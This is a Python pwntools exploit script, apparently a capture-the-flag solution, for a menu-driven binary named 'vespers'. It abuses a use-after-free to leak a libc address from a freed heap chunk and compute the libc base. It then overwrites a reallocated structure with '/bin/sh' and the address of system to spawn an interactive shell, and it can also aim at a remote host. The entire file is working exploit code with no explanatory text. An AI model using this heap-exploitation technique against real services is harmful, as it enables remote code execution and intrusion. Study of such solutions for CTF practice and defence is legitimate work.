#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./vespers', checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
libc = ELF('./libc.so_3.6', checksec=False)

PROMPT = b'> '


def start(gdbscript=None):
    if args.REMOTE:
        return remote(args.HOST, int(args.PORT))
    if args.GDB:
        return gdb.debug([elf.path], gdbscript=gdbscript or '', aslr=False)
    return process([elf.path])


def menu(p, choice):
    p.sendlineafter(PROMPT, str(choice).encode())


def recruit(p, name, style, tlen, transcript):
    menu(p, 1)
    p.sendlineafter(b'Name this chorister: ', name)
    p.sendlineafter(b'Harmony): ', str(style).encode())
    p.sendlineafter(b'): ', str(tlen).encode())
    p.sendafter(b'raw bytes): ', transcript.ljust(tlen, b'\x00'))
    p.recvuntil(b'Chorister seated at position')
    p.recvline()


def retire(p, idx):
    menu(p, 2)
    p.sendlineafter(b'Retire which seat? ', str(idx).encode())
    p.recvline()


def restore(p, idx):
    menu(p, 3)
    p.sendlineafter(b'Restore which seat? ', str(idx).encode())
    p.recvline()


def inscribe(p, idx, data, size):
    menu(p, 4)
    p.sendlineafter(b'Inscribe which seat? ', str(idx).encode())
    p.sendafter(b'raw bytes to inscribe: ', data.ljust(size, b'\x00'))
    p.recvuntil(b'inscribed.')


def recite(p, idx, size):
    menu(p, 5)
    p.sendlineafter(b'Recite which seat? ', str(idx).encode())
    p.recvuntil(b' bytes):\n')
    return p.recvn(size)


def rename(p, idx, data):
    menu(p, 6)
    p.sendlineafter(b'Rename which seat? ', str(idx).encode())
    p.sendafter(b'raw bytes): ', data.ljust(0x37, b'\x00'))
    p.recvuntil(b'corrected.')


def roster(p):
    menu(p, 7)
    p.recvuntil(b'--- Choir Ledger ---\n')
    out = {}
    while True:
        line = p.recvuntil(b': ', timeout=1)
        if b'Seat' not in line:
            break
        idx = int(line.split(b'Seat ')[1].split(b' ')[0])
        state = b'active' if b'[active]' in line else b'archived'
        out[idx] = (state, p.recvn(0x38))
        p.recvn(1)
    return out


def perform(p):
    menu(p, 8)


if __name__ == '__main__':
    p = start()

    recruit(p, b'AAAA', 0, 0x500, b'A')
    recruit(p, b'BBBB', 0, 0x20, b'B')

    retire(p, 0)
    restore(p, 0)

    leak = u64(recite(p, 0, 0x500)[:8])
    log.info('raw leak: %#x', leak)

    UNSORTED_OFF = 0x21ace0
    libc.address = leak - UNSORTED_OFF
    log.success('libc base: %#x', libc.address)
    log.info('system:    %#x', libc.sym.system)
    assert libc.address & 0xfff == 0, 'libc offset wrong'

    retire(p, 1)

    payload  = b'/bin/sh\x00'.ljust(0x38, b'\x00')
    payload += p64(libc.sym.system)
    payload += p64(0)
    payload += p64(0)
    payload += p32(1)
    payload  = payload.ljust(0x58, b'\x00')

    recruit(p, b'CCCC', 0, 0x58, payload)

    menu(p, 8)

    p.interactive()
